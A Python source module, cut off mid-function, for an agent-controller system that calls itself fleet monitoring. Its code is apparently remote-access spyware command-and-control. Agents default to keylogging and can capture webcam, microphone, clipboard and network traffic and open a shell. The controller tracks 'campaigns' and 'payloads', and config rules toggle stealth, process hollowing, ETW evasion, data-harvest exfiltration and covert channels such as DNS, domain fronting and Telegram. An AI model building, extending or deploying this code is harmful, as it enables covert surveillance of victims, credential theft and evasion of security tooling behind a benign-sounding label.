"""
Distributed Fleet Management - Agent-Controller Architecture.

A robust distributed system for managing multiple monitoring agents from a central controller.
Provides secure communication, command distribution, and fleet coordination.
"""

from __future__ import annotations

import asyncio
import base64
import contextlib
import itertools
import json
import logging
import os
import re
import sys
import threading
import time
from collections.abc import Callable
from dataclasses import asdict, dataclass, field
from enum import Enum, auto
from pathlib import Path
from typing import Any
from uuid import uuid4

import requests

from fleet.commands import COMMAND_REGISTRY, HANDLER_REGISTRY
from transport.base import BaseTransport
from transport.http_transport import HttpTransport
from utils.crypto import (
    decrypt_with_private_key,
    encrypt_with_public_key,
    generate_rsa_key_pair,
    sign_with_private_key,
)

logger = logging.getLogger(__name__)


def _delayed_reexec(delay: float) -> None:
    """Sleep *delay* seconds then replace the current process image."""
    if delay > 0:
        time.sleep(delay)
    try:
        from utils.process import PIDLock

        PIDLock().pid_file.unlink(missing_ok=True)
    except OSError:
        pass
    os.execv(sys.executable, [sys.executable, *sys.argv])


def _flatten_patch(patch: dict[str, Any], prefix: str = "") -> dict[str, Any]:
    """Flatten a nested config patch into dotted-key/value pairs."""
    flat: dict[str, Any] = {}
    for key, value in patch.items():
        full = f"{prefix}.{key}" if prefix else str(key)
        if isinstance(value, dict):
            flat.update(_flatten_patch(value, full))
        else:
            flat[full] = value
    return flat


def _set_nested(target: dict[str, Any], dotted_key: str, value: Any) -> None:
    parts = dotted_key.split(".")
    cursor = target
    for part in parts[:-1]:
        cursor = cursor.setdefault(part, {})
    cursor[parts[-1]] = value


def _is_bool(value: Any) -> bool:
    return isinstance(value, bool)


def _is_number(value: Any) -> bool:
    return isinstance(value, (int, float)) and not isinstance(value, bool)


_SAFE_PATCH_RULES: list[tuple[re.Pattern[str], Callable[[Any], str | None]]] = [
    (
        re.compile(r"^general\.report_interval$"),
        lambda v: None if _is_number(v) and v >= 1 else "expected number >= 1",
    ),
    (
        re.compile(r"^capture\.[a-z_]+\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^capture\.[a-z_]+\.(poll_interval|interval)$"),
        lambda v: None if _is_number(v) and v > 0 else "expected positive number",
    ),
    (
        re.compile(r"^capture\.screenshot\.quality$"),
        lambda v: None if _is_number(v) and 1 <= v <= 100 else "expected number 1-100",
    ),
    (
        re.compile(r"^stealth\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^stealth\.level$"),
        lambda v: (
            None
            if isinstance(v, str) and v in {"off", "low", "medium", "high", "maximum"}
            else "expected off|low|medium|high|maximum"
        ),
    ),
    (
        re.compile(r"^stealth\.(hollowing|etw)\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^harvest\.(enabled|change_detection|exfil)$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^harvest\.interval_seconds$"),
        lambda v: None if _is_number(v) and v >= 1 else "expected number >= 1",
    ),
    (
        re.compile(r"^harvest\.sources$"),
        lambda v: (
            None
            if isinstance(v, list) and all(isinstance(s, str) for s in v)
            else "expected list of strings"
        ),
    ),
    (
        re.compile(r"^recording\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^c2\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^adaptive\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^adaptive\.(base_interval|idle_interval|burst_interval)$"),
        lambda v: None if _is_number(v) and v > 0 else "expected positive number",
    ),
    (
        re.compile(r"^adaptive\.idle_pause_seconds$"),
        lambda v: None if _is_number(v) and v >= 0 else "expected number >= 0",
    ),
    (
        re.compile(
            r"^adaptive\.(cpu_high_threshold|cpu_critical_threshold|memory_high_threshold|battery_saver_threshold)$"
        ),
        lambda v: None if _is_number(v) and 0 <= v <= 100 else "expected number 0-100",
    ),
    (
        re.compile(r"^resources\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^resources\.cpu_limit$"),
        lambda v: None if _is_number(v) and 0 <= v <= 100 else "expected number 0-100",
    ),
    (
        re.compile(r"^resources\.(memory_limit_mb|disk_limit_mb)$"),
        lambda v: None if _is_number(v) and v > 0 else "expected positive number",
    ),
    (
        re.compile(r"^resources\.check_interval$"),
        lambda v: None if _is_number(v) and v > 0 else "expected positive number",
    ),
    (
        re.compile(r"^transport\.method$"),
        lambda v: (
            None
            if isinstance(v, str)
            and v
            in {
                "http",
                "websocket",
                "dns",
                "https_covert",
                "domain_fronting",
                "email",
                "telegram",
            }
            else "expected valid transport method"
        ),
    ),
    (
        re.compile(r"^transport\.http\.(url|timeout)$"),
        lambda v: (
            None
            if isinstance(v, str) or (_is_number(v) and v > 0)
            else "expected string or positive number"
        ),
    ),
    (
        re.compile(r"^transport\.(batch_size|retry_attempts)$"),
        lambda v: None if _is_number(v) and v >= 0 else "expected number >= 0",
    ),
    (
        re.compile(r"^transport\.failover\.enabled$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^fleet\.(enabled|enrollment\.required)$"),
        lambda v: None if _is_bool(v) else "expected bool",
    ),
    (
        re.compile(r"^fleet\.agent\.controller_url$"),
        lambda v: None if isinstance(v, str) else "expected str",
    ),
    (
        re.compile(r"^fleet\.agent\.(heartbeat_interval|command_poll_interval)$"),
        lambda v: None if _is_number(v) and v > 0 else "expected positive number",
    ),
]


def _validate_patch_value(key: str, value: Any) -> str | None:
    for pattern, validator in _SAFE_PATCH_RULES:
        if pattern.match(key):
            return validator(value)
    return "not_allowed"


def _merge_nested(base: dict[str, Any], overlay: dict[str, Any]) -> dict[str, Any]:
    result = dict(base)
    for key, value in overlay.items():
        if key in result and isinstance(result[key], dict) and isinstance(value, dict):
            result[key] = _merge_nested(result[key], value)
        else:
            result[key] = value
    return result


class AgentStatus(Enum):
    """Agent connection status."""

    ONLINE = auto()
    OFFLINE = auto()
    BUSY = auto()
    ERROR = auto()
    UNREGISTERED = auto()


class CommandStatus(Enum):
    """Command execution status."""

    PENDING = auto()
    QUEUED = auto()
    SENT = auto()
    RECEIVED = auto()
    EXECUTING = auto()
    COMPLETED = auto()
    FAILED = auto()
    CANCELLED = auto()
    TIMEOUT = auto()


class CommandPriority(Enum):
    """Command priority levels."""

    CRITICAL = 0
    HIGH = 1
    NORMAL = 2
    LOW = 3


@dataclass(frozen=True)
class AgentCapabilities:
    """Agent capabilities bitmask."""

    keylogging: bool = True
    screenshots: bool = False
    file_upload: bool = False
    file_download: bool = False
    clipboard_monitor: bool = False
    microphone_record: bool = False
    webcam_capture: bool = False
    process_monitor: bool = False
    network_sniff: bool = False
    shell_access: bool = False


@dataclass
class AgentMetadata:
    """Metadata about a registered agent."""

    agent_id: str
    hostname: str
    platform: str
    version: str
    ip_address: str
    mac_address: str
    capabilities: AgentCapabilities
    first_seen: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)
    status: AgentStatus = AgentStatus.ONLINE
    uptime: float = 0.0
    total_commands_executed: int = 0
    failed_commands: int = 0
    tags: set[str] = field(default_factory=set)
    campaign: str = ""
    payload_id: str = ""

    def to_dict(self) -> dict[str, Any]:
        """Convert to dictionary for serialization."""
        return {
            "agent_id": self.agent_id,
            "hostname": self.hostname,
            "platform": self.platform,
            "version": self.version,
            "ip_address": self.ip_address,
            "mac_address": self.mac_address,
            "capabilities": asdict(self.capabilities),
            "first_seen": self.first_seen,
            "last_seen": self.last_seen,
            "status": self.status.name,
            "uptime": self.uptime,
            "total_commands_executed": self.total_commands_executed,
            "failed_commands": self.failed_commands,
            "tags": list(self.tags),
            "campaign": self.campaign,
            "payload_id": self.payload_id,
        }


@dataclass
class Command:
    """Command to be executed by agents."""

    command_id: str
    agent_id: str
    action: str
    parameters: dict[str, Any]
    priority: CommandPriority
    timestamp: float = field(default_factory=time.time)
    timeout: float = 300.0  # 5 minutes default timeout
    retries: int = 3
    status: CommandStatus = CommandStatus.PENDING
    result: dict[str, Any] | None = None
    error_message: str | None = None
    started_at: float | None = None
    completed_at: float | None = None

    @property
    def is_expired(self) -> bool:
        """Check if command has expired."""
        if self.status in (CommandStatus.COMPLETED, CommandStatus.FAILED, CommandStatus.CANCELLED):
            return False
        return time.time() - self.timestamp > self.timeout

    def to_dict(self) -> dict[str, Any]:
        """Convert to dictionary for transmission."""
        return {
            "command_id": self.command_id,
            "agent_id": self.agent_id,
            "action": self.action,
            "parameters": self.parameters,
            "timestamp": self.timestamp,
            "priority": self.priority.name,
            "timeout": self.timeout,
        }


class ProtocolMessage:
    """Message format for agent-controller communication."""

    VERSION = "1.0"

    def __init__(
        self,
        msg_type: str,
        payload: dict[str, Any],
        agent_id: str | None = None,
        signature: bytes | None = None,
    ):
        self.msg_type = msg_type
        self.payload = payload
        self.agent_id = agent_id
        self.timestamp = time.time()
        self.version = self.VERSION
        self.signature = signature

    def to_bytes(self) -> bytes:
        """Serialize message to bytes."""
        signature_b64 = base64.b64encode(self.signature).decode("ascii") if self.signature else None
        data = {
            "version": self.version,
            "type": self.msg_type,
            "agent_id": self.agent_id,
            "timestamp": self.timestamp,
            "payload": self.payload,
            "signature": signature_b64,
        }
        return json.dumps(data).encode("utf-8")

    @classmethod
    def from_bytes(cls, data: bytes) -> ProtocolMessage:
        """Deserialize message from bytes."""
        parsed = json.loads(data.decode("utf-8"))
        sig = parsed.get("signature")
        return cls(
            msg_type=parsed["type"],
            payload=parsed["payload"],
            agent_id=parsed.get("agent_id"),
            signature=base64.b64decode(sig) if sig else None,
        )


class SecureChannel:
    """Encrypted communication channel between agent and controller."""

    def __init__(self):
        self.private_key: bytes | None = None
        self.public_key: bytes | None = None
        self.remote_public_key: bytes | None = None
        self.session_key: bytes | None = None
        self._initialized = False

    def initialize(self) -> tuple[bytes, bytes]:
        """Generate key pair for this channel."""
        pub_key, priv_key = generate_rsa_key_pair()
        self.public_key = pub_key
        self.private_key = priv_key
        self._initialized = True
        return pub_key, priv_key

    def set_remote_key(self, remote_public_key: bytes) -> None:
        """Set the remote party's public key."""
        self.remote_public_key = remote_public_key

    def encrypt(self, data: bytes) -> bytes:
        """Encrypt data using remote public key."""
        if not self.remote_public_key:
            raise ValueError("Remote public key not set")
        return encrypt_with_public_key(self.remote_public_key, data)

    def decrypt(self, data: bytes) -> bytes:
        """Decrypt data using local private key."""
        if not self.private_key:
            raise ValueError("Private key not initialized")
        return decrypt_with_private_key(self.private_key, data)

    def sign(self, data: bytes) -> bytes:
        """Sign data with private key using RSA-PSS."""
        if not self.private_key:
            raise ValueError("Private key not initialized")
        return sign_with_private_key(self.private_key, data)


class Controller:
    """
    Central controller managing a fleet of agents.

    Features:
    - Agent registration and authentication
    - Secure command distribution
    - Fleet-wide operations (broadcast commands)
    - Status monitoring and health checks
    - Command queuing with priority
    """

    def __init__(self, config: dict[str, Any]) -> None:
        self.config = config
        self.agents: dict[str, AgentMetadata] = {}
        self.commands: dict[str, Command] = {}
        self.command_queues: dict[str, asyncio.PriorityQueue[tuple[int, int, Command]]] = {}
        self.agent_channels: dict[str, SecureChannel] = {}
        self.agent_transports: dict[str, BaseTransport] = {}
        self.running = False
        self._command_counter = itertools.count()
        self._command_processor_task: asyncio.Task | None = None
        self._cleanup_task: asyncio.Task | None = None
        # Lock protecting shared mutable state (agents, commands, command_queues,
        # agent_channels, agent_transports) from concurrent async task access.
        self._lock = asyncio.Lock()
        # Threading lock for synchronous callers (e.g. send_command) that
        # cannot acquire the async lock.
        self._sync_lock = threading.Lock()
        # Optional dashboard alert hook: called with a dict spec
        self.alert_callback: Callable[[dict[str, Any]], None] | None = None

        # Configuration
        self.heartbeat_timeout = float(config.get("heartbeat_timeout", 120))
        self.max_command_history = int(config.get("max_command_history", 1000))
        self.cleanup_interval = float(config.get("cleanup_interval", 300))

    async def start(self) -> None:
        """Start the controller service."""
        self.running = True
        self._command_processor_task = asyncio.create_task(self._process_commands())
        self._cleanup_task = asyncio.create_task(self._cleanup_loop())
        logger.info("Controller started")

    async def stop(self) -> None:
        """Stop the controller service."""
        self.running = False

        for task in (self._command_processor_task, self._cleanup_task):
            if task:
                task.cancel()
                with contextlib.suppress(asyncio.CancelledError):
                    await task

        # Close all transport connections
        for agent_id, transport in list(self.agent_transports.items()):
            try:
                transport.disconnect()
            except Exception as e:
                logger.debug("Error disconnecting transport for agent %s: %s", agent_id, e)

        logger.info("Controller stopped")

    async def register_agent(
        self, metadata: AgentMetadata, transport: BaseTransport, public_key: bytes
    ) -> SecureChannel:
        """Register a new agent with the controller.

        Acquires ``self._lock`` to safely mutate shared dicts and offloads
        the blocking storage call (if a storage backend is attached) via
        ``asyncio.to_thread``.
        """
        agent_id = metadata.agent_id

        # Create secure channel
        channel = SecureChannel()
        channel.initialize()
        channel.set_remote_key(public_key)

        async with self._lock:
            is_new = agent_id not in self.agents
            self.agents[agent_id] = metadata
            self.agent_channels[agent_id] = channel
            self.agent_transports[agent_id] = transport
            self.command_queues[agent_id] = asyncio.PriorityQueue()

        logger.info(f"Agent registered: {agent_id} ({metadata.hostname})")
        if is_new:
            self._raise_alert(
                "agent_online",
                f"Agent {metadata.hostname or agent_id} came online",
                agent_id,
            )
        return channel

    def _raise_alert(
        self, kind: str, message: str, agent_id: str = "", level: str = "info"
    ) -> None:
        callback = getattr(self, "alert_callback", None)
        if callback is not None:
            try:
                callback(
                    {
                        "kind": kind,
                        "message": message,
                        "agent_id": agent_id,
                        "level": level,
                    }
                )
            except Exception:
                logger.debug("Alert callback failed", exc_info=True)

    def unregister_agent(self, agent_id: str) -> None:
        """Unregister an agent."""
        agent = self.agents.pop(agent_id, None)
        if agent is None:
            return

        agent.status = AgentStatus.UNREGISTERED
        self.agent_channels.pop(agent_id, None)
        self.command_queues.pop(agent_id, None)

        transport = self.agent_transports.pop(agent_id, None)
        if transport:
            try:
                transport.disconnect()
            except Exception as e:
                logger.debug("Error disconnecting transport for agent %s: %s", agent_id, e)

        logger.info(f"Agent unregistered: {agent_id}")

    def send_command(
        self,
        agent_id: str,
        action: str,
        parameters: dict[str, Any],
        priority: CommandPriority = CommandPriority.NORMAL,
        timeout: float = 300.0,
    ) -> str | None:
        """Send a command to a specific agent (thread-safe)."""
        with self._sync_lock:
            if agent_id not in self.agents:
                logger.error(f"Cannot send command: agent {agent_id} not found")
                return None

            command = Command(
                command_id=str(uuid4()),
                agent_id=agent_id,
                action=action,
                parameters=parameters,
                priority=priority,
                timeout=timeout,
            )

            # Add to agent's command queue with monotonic counter as tiebreaker.
            # We must check for the queue BEFORE registering the command so that
            # an orphaned entry is never left in self.commands.
            queue = self.command_queues.get(agent_id)
            if not queue:
                logger.error(
                    f"Cannot send command: no command queue for agent {agent_id} "
                    f"(agent may have been unregistered concurrently)"
                )
                return None

            self.commands[command.command_id] = command

            seq = next(self._command_counter)
            # Use put_nowait() for sync-safe, non-blocking enqueue.
            # asyncio.PriorityQueue.put_nowait() is thread-safe and doesn't require
            # an event loop, avoiding RuntimeError in sync contexts.
            try:
                queue.put_nowait((priority.value, seq, command))
                logger.info(f"Command {command.command_id} queued for agent {agent_id}")
            except asyncio.QueueFull:
                logger.error(f"Command queue full for agent {agent_id}, dropping command")
                del self.commands[command.command_id]
                return None

            return command.command_id

    def broadcast_command(
        self,
        action: str,
        parameters: dict[str, Any],
        priority: CommandPriority = CommandPriority.NORMAL,
        filter_func: Callable[[AgentMetadata], bool] | None = None,
    ) -> list[str]:
        """Broadcast a command to multiple agents."""
        command_ids = []

        # Snapshot to avoid RuntimeError if dict mutates during iteration
        for agent_id, metadata in list(self.agents.items()):
            if filter_func and not filter_func(metadata):
                continue

            command_id = self.send_command(agent_id, action, parameters, priority)
            if command_id:
                command_ids.append(command_id)

        logger.info(f"Broadcast command sent to {len(command_ids)} agents")
        return command_ids

    def get_agent(self, agent_id: str) -> AgentMetadata | None:
        """Get metadata for a specific agent."""
        return self.agents.get(agent_id)

    def get_all_agents(self) -> list[AgentMetadata]:
        """Get metadata for all registered agents."""
        return list(self.agents.values())

    def get_command(self, command_id: str) -> Command | None:
        """Get command by ID."""
        return self.commands.get(command_id)

    def get_agent_commands(self, agent_id: str) -> list[Command]:
        """Get all commands for an agent."""
        return [cmd for cmd in self.commands.values() if cmd.agent_id == agent_id]

    async def handle_heartbeat(self, agent_id: str, data: dict[str, Any]) -> None:
        """Handle heartbeat from an agent."""
        previous_status: AgentStatus | None = None
        new_status: AgentStatus | None = None
        async with self._lock:
            agent = self.agents.get(agent_id)
            if not agent:
                logger.warning(f"Heartbeat from unknown agent: {agent_id}")
                return

            previous_status = agent.status
            agent.last_seen = time.time()
            status_name = data.get("status", "ONLINE")
            try:
                agent.status = AgentStatus[status_name]
            except KeyError:
                logger.warning("Unknown agent status %r, keeping current status", status_name)
            new_status = agent.status
            agent.uptime = data.get("uptime", 0.0)

            # Update capabilities if provided
            if "capabilities" in data:
                agent.capabilities = AgentCapabilities(**data["capabilities"])

        if previous_status != new_status and new_status is not None:
            if new_status == AgentStatus.ONLINE:
                self._raise_alert("agent_online", f"Agent {agent_id} came online", agent_id)
            elif new_status == AgentStatus.OFFLINE:
                self._raise_alert(
                    "agent_offline",
                    f"Agent {agent_id} went offline",
                    agent_id,
                    level="warning",
                )

    async def handle_command_response(
        self, agent_id: str, command_id: str, result: dict[str, Any]
    ) -> None:
        """Handle command response from an agent."""
        async with self._lock:
            command = self.commands.get(command_id)
            if not command:
                logger.warning(f"Response for unknown command: {command_id}")
                return

            command.result = result
            command.completed_at = time.time()

            if result.get("success", False):
                command.status = CommandStatus.COMPLETED
                agent = self.agents.get(agent_id)
                if agent:
                    agent.total_commands_executed += 1
                logger.info(f"Command {command_id} completed successfully")
            else:
                command.status = CommandStatus.FAILED
                command.error_message = result.get("error")
                agent = self.agents.get(agent_id)
                if agent:
                    agent.failed_commands += 1
                logger.error(f"Command {command_id} failed: {command.error_message}")

    async def _process_commands(self) -> None:
        """Process commands from queues and send to agents.

        Only drains queues for agents that have a real transport (e.g. WebSocket).
        REST-polling agents register with ``transport=None``; their commands stay
        in the queue until the agent polls ``GET /commands``.
        """
        while self.running:
            try:
                # Snapshot under lock to avoid RuntimeError if dict mutates
                async with self._lock:
                    items = list(self.command_queues.items())
                    transport_snapshot = dict(self.agent_transports)
                    agents_snapshot = set(self.agents.keys())

                for agent_id, queue in items:
                    if agent_id not in agents_snapshot:
                        continue

                    # Skip REST-polling agents — they have no transport and will
                    # drain their queue themselves via the GET /commands endpoint.
                    if not transport_snapshot.get(agent_id):
                        continue

                    try:
                        _, _seq, command = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        continue

                    await self._send_command_to_agent(agent_id, command)

                    # Re-queue on failure if retries remain — hold the lock
                    # so retry mutations don't race with handle_command_response.
                    async with self._lock:
                        if command.status == CommandStatus.FAILED and command.retries > 0:
                            command.retries -= 1
                            command.status = CommandStatus.PENDING
                            command.error_message = None
                            seq = next(self._command_counter)
                            try:
                                queue.put_nowait((command.priority.value, seq, command))
                                logger.info(
                                    "Command %s re-queued for agent %s (%d retries left)",
                                    command.command_id,
                                    agent_id,
                                    command.retries,
                                )
                            except asyncio.QueueFull:
                                command.status = CommandStatus.FAILED
                                logger.error(
                                    "Cannot re-queue command %s: queue full", command.command_id
                                )

                await asyncio.sleep(0.1)  # Prevent CPU spinning
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error("Error processing commands: %s", e, exc_info=True)

    async def _send_command_to_agent(self, agent_id: str, command: Command) -> None:
        """Send a command to an agent.

        Snapshots shared state under ``self._lock``, performs I/O without the
        lock (encryption + transport send), then updates command state under
        the lock so mutations don't race with ``handle_command_response``.
        """
        # Snapshot shared references under the lock
        async with self._lock:
            agent = self.agents.get(agent_id)
            transport = self.agent_transports.get(agent_id)
            channel = self.agent_channels.get(agent_id)

        if not all([agent, transport, channel]):
            logger.error(f"Cannot send command: agent {agent_id} incomplete setup")
            async with self._lock:
                command.status = CommandStatus.FAILED
            return

        # Type narrowing for the type checker
        assert transport is not None
        assert channel is not None

        try:
            # Hybrid encryption: AES-GCM for payload, RSA for session key
            command_data = json.dumps(command.to_dict()).encode()

            # Generate random AES session key and encrypt payload with AES-GCM
            session_key = os.urandom(32)
            nonce = os.urandom(12)

            from cryptography.hazmat.primitives.ciphers.aead import AESGCM

            aesgcm = AESGCM(session_key)
            aes_ciphertext = aesgcm.encrypt(nonce, command_data, None)
            # aes_ciphertext includes the 16-byte tag appended by AESGCM

            # RSA-encrypt the AES session key
            encrypted_session_key = channel.encrypt(session_key)

            # Sign the original plaintext
            signature = channel.sign(command_data)

            # Build message with base64-encoded binary blobs
            message = ProtocolMessage(
                msg_type="command",
                payload={
                    "encrypted_session_key": base64.b64encode(encrypted_session_key).decode(
                        "ascii"
                    ),
                    "aes_ciphertext": base64.b64encode(aes_ciphertext).decode("ascii"),
                    "nonce": base64.b64encode(nonce).decode("ascii"),
                    "signature": base64.b64encode(signature).decode("ascii"),
                },
                agent_id=agent_id,
            )

            # Send via transport (I/O — offloaded to thread pool to avoid
            # blocking the async event loop with synchronous network I/O)
            loop = asyncio.get_running_loop()
            success = await loop.run_in_executor(None, transport.send, message.to_bytes())

            # Update command state under lock to avoid racing with
            # handle_command_response which also modifies command state.
            async with self._lock:
                if success:
                    command.status = CommandStatus.SENT
                    command.started_at = time.time()
                    logger.info(f"Command {command.command_id} sent to agent {agent_id}")
                else:
                    command.status = CommandStatus.FAILED
                    logger.error(f"Failed to send command {command.command_id} to agent {agent_id}")

        except Exception as e:
            async with self._lock:
                command.status = CommandStatus.FAILED
                command.error_message = str(e)
            logger.error(f"Error sending command {command.command_id}: {e}")

    async def _cleanup_loop(self) -> None:
        """Periodic cleanup of stale agents and old commands."""
        while self.running:
            try:
                await asyncio.sleep(self.cleanup_interval)

                current_time = time.time()

                newly_offline: list[str] = []
                async with self._lock:
                    # Check for stale agents
                    for agent_id, agent in list(self.agents.items()):
                        if current_time - agent.last_seen > self.heartbeat_timeout:
                            if agent.status != AgentStatus.OFFLINE:
                                newly_offline.append(agent_id)
                            agent.status = AgentStatus.OFFLINE
                            logger.warning(f"Agent {agent_id} marked as offline (timeout)")

                    # Clean up old completed commands (>1 hour)
                    commands_to_remove = []
                    for cmd_id, command in list(self.commands.items()):
                        if (
                            command.status
                            in (
                                CommandStatus.COMPLETED,
                                CommandStatus.FAILED,
                                CommandStatus.CANCELLED,
                            )
                            and command.completed_at
                            and current_time - command.completed_at > 3600
                        ):
                            commands_to_remove.append(cmd_id)

                    # Also expire stale PENDING/SENT commands past their timeout
                    for cmd_id, command in list(self.commands.items()):
                        if command.status in (CommandStatus.PENDING, CommandStatus.SENT):
                            age = current_time - command.timestamp
                            if age > command.timeout:
                                command.status = CommandStatus.FAILED
                                command.error_message = "Timed out"
                                command.completed_at = current_time
                                commands_to_remove.append(cmd_id)

                    for cmd_id in commands_to_remove:
                        del self.commands[cmd_id]

                    if commands_to_remove:
                        logger.info(f"Cleaned up {len(commands_to_remove)} old commands")

                    # Enforce max_command_history to prevent unbounded growth.
                    # Only evict commands in terminal states to avoid dropping commands
                    # that are still in-flight (PENDING, QUEUED, SENT, EXECUTING).
                    _terminal = (
                        CommandStatus.COMPLETED,
                        CommandStatus.FAILED,
                        CommandStatus.CANCELLED,
                        CommandStatus.TIMEOUT,
                    )
                    evictable = [
                        (cid, cmd) for cid, cmd in self.commands.items() if cmd.status in _terminal
                    ]
                    excess = len(self.commands) - self.max_command_history
                    if excess > 0 and evictable:
                        evictable.sort(key=lambda kv: kv[1].timestamp)
                        evict_count = min(excess, len(evictable))
                        for cmd_id, _ in evictable[:evict_count]:
                            del self.commands[cmd_id]
                        if evict_count:
                            logger.info(
                                "Evicted %d terminal commands to enforce max_command_history=%d",
                                evict_count,
                                self.max_command_history,
                            )

                for offline_id in newly_offline:
                    self._raise_alert(
                        "agent_offline",
                        f"Agent {offline_id} went offline",
                        offline_id,
                        level="warning",
                    )

            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error("Error in cleanup loop: %s", e, exc_info=True)


class Agent:
    """
    Agent that connects to a central controller.

    Features:
    - Automatic registration and heartbeat
    - Secure command execution
    - Status reporting
    - Automatic reconnection
    """

    def __init__(self, config: dict[str, Any]) -> None:
        self.config = config
        self.agent_id = config.get("agent_id", str(uuid4()))
        self.controller_url = config.get("controller_url")
        self.hostname = config.get("hostname", "unknown")
        self.platform = config.get("platform", "unknown")
        self.version = config.get("version", "1.0.0")
        self.mac_address = config.get("mac_address", "00:00:00:00:00:00")

        # Capabilities
        self.capabilities = AgentCapabilities(
            keylogging=config.get("cap_keylogging", True),
            screenshots=config.get("cap_screenshots", False),
            file_upload=config.get("cap_file_upload", False),
            file_download=config.get("cap_file_download", False),
            clipboard_monitor=config.get("cap_clipboard", False),
            microphone_record=config.get("cap_microphone", False),
            webcam_capture=config.get("cap_webcam", False),
            process_monitor=config.get("cap_process", False),
            network_sniff=config.get("cap_network", False),
            shell_access=config.get("cap_shell", False),
        )

        # Communication
        self.transport: BaseTransport | None = None
        self.secure_channel = SecureChannel()
        self.public_key, self.private_key = self.secure_channel.initialize()

        # State
        self.running = False
        self.registered = False
        self.uptime = 0.0
        self.start_time = time.time()
        self.command_handlers: dict[str, Callable[[dict[str, Any]], dict[str, Any]]] = {}
        self._heartbeat_task: asyncio.Task | None = None
        self._command_listener_task: asyncio.Task | None = None
        self._shutdown_requested = False  # Set by _handle_shutdown() for graceful stop

        # Shared runtime state injected by main.py / FleetAgent callers
        overrides = config.get("runtime_overrides")
        self.runtime_overrides: dict[str, bool] = overrides if isinstance(overrides, dict) else {}
        self.global_config: dict[str, Any] = (
            config.get("global_config") if isinstance(config.get("global_config"), dict) else {}
        ) or {}
        self.hot_switch: Any = config.get("hot_switch")
        self.harvest_scheduler: Any = config.get("harvest_scheduler")
        self.session_recorder: Any = config.get("session_recorder")
        self.stealth: Any = config.get("stealth")
        self.adaptive_engine: Any = config.get("adaptive_engine")
        self.resource_manager: Any = config.get("resource_manager")
        if self.adaptive_engine is None and isinstance(self.global_config, dict):
            try:
                from capture.adaptive_engine import AdaptiveEngine

                self.adaptive_engine = AdaptiveEngine(self.global_config)
            except Exception:  # pragma: no cover - defensive
                self.adaptive_engine = None
        if self.resource_manager is None and isinstance(self.global_config, dict):
            try:
                from capture.resource_manager import ResourceManager

                self.resource_manager = ResourceManager(self.global_config)
            except Exception:  # pragma: no cover - defensive
                self.resource_manager = None
        self.rootkit_manager: Any = None
        self._session_store: Any = None
        self._sleep_until: float = 0.0
        self._restart_requested = False

        # Intervals
        self.heartbeat_interval = float(config.get("heartbeat_interval", 60))
        self.reconnect_interval = float(config.get("reconnect_interval", 30))
        self.max_retries = int(config.get("max_retries", 5))

        # Register default command handlers
        self._register_default_handlers()

    def _register_default_handlers(self) -> None:
        """Register command handlers declared in :mod:`fleet.commands`.

        Stateless handlers come straight from ``HANDLER_REGISTRY``; actions
        whose implementation needs agent state bind to the existing
        ``_handle_<action>`` methods.
        """
        self.command_handlers.update(HANDLER_REGISTRY)
        for action in COMMAND_REGISTRY:
            method = getattr(self, f"_handle_{action}", None)
            if callable(method):
                self.command_handlers[action] = method

    def command_registry(self) -> list[dict[str, Any]]:
        """Return the serialised command registry for the dashboard API."""
        from fleet.commands import list_commands

        return list_commands()

    async def start(self) -> None:
        """Start the agent service."""
        self.running = True
        self.start_time = time.time()

        # Initialize transport using config-driven factory
        transport_method = self.config.get("transport_method", "http")
        try:
            from transport import create_transport_for_method

            # Build a minimal config dict for the transport factory
            transport_config = {
                "transport": {
                    transport_method: {
                        "url": self.controller_url,
                        "method": "POST",
                        "headers": {"Content-Type": "application/json"},
                    }
                }
            }
            self.transport = create_transport_for_method(transport_config, transport_method)
        except Exception as e:
            # Fallback to HttpTransport if factory fails
            logger.warning(f"Transport factory failed ({e}), falling back to HttpTransport")
            self.transport = HttpTransport(
                {
                    "url": self.controller_url,
                    "method": "POST",
                    "headers": {"Content-Type": "application/json"},
                }
            )

        # Attempt registration
        await self._register()

        # Start background tasks
        self._heartbeat_task = asyncio.create_task(self._heartbeat_loop())
        self._command_listener_task = asyncio.create_task(self._command_listener())

        logger.info(f"Agent {self.agent_id} started")

    async def stop(self) -> None:
        """Stop the agent service."""
        self.running = False

        for task in (self._heartbeat_task, self._command_listener_task):
            if task:
                task.cancel()
                with contextlib.suppress(asyncio.CancelledError):
                    await task

        if self.transport:
            self.transport.disconnect()

        logger.info(f"Agent {self.agent_id} stopped")

    async def _register(self) -> bool:
        """Register with the controller."""
        try:
            # Get IP address (non-blocking)
            import socket

            loop = asyncio.get_running_loop()
            ip_address = await loop.run_in_executor(
                None, lambda: socket.gethostbyname(socket.gethostname())
            )

            metadata = AgentMetadata(
                agent_id=self.agent_id,
                hostname=self.hostname,
                platform=self.platform,
                version=self.version,
                ip_address=ip_address,
                mac_address=self.mac_address,
                capabilities=self.capabilities,
            )

            message = ProtocolMessage(
                msg_type="register",
                payload={"metadata": metadata.to_dict(), "public_key": self.public_key.decode()},
                agent_id=self.agent_id,
            )

            if not self.transport:
                raise ValueError("Transport not initialized")
            success = self.transport.send(message.to_bytes())
            if success:
                self.registered = True
                logger.info(f"Agent {self.agent_id} registered successfully")

            return success

        except Exception as e:
            logger.error(f"Registration failed: {e}")
            return False

    async def _heartbeat_loop(self) -> None:
        """Send periodic heartbeats to controller."""
        while self.running:
            try:
                await asyncio.sleep(self.heartbeat_interval)

                self.uptime = time.time() - self.start_time

                message = ProtocolMessage(
                    msg_type="heartbeat",
                    payload={
                        "uptime": self.uptime,
                        "status": "ONLINE",
                        "capabilities": asdict(self.capabilities),
                    },
                    agent_id=self.agent_id,
                )

                if not self.transport:
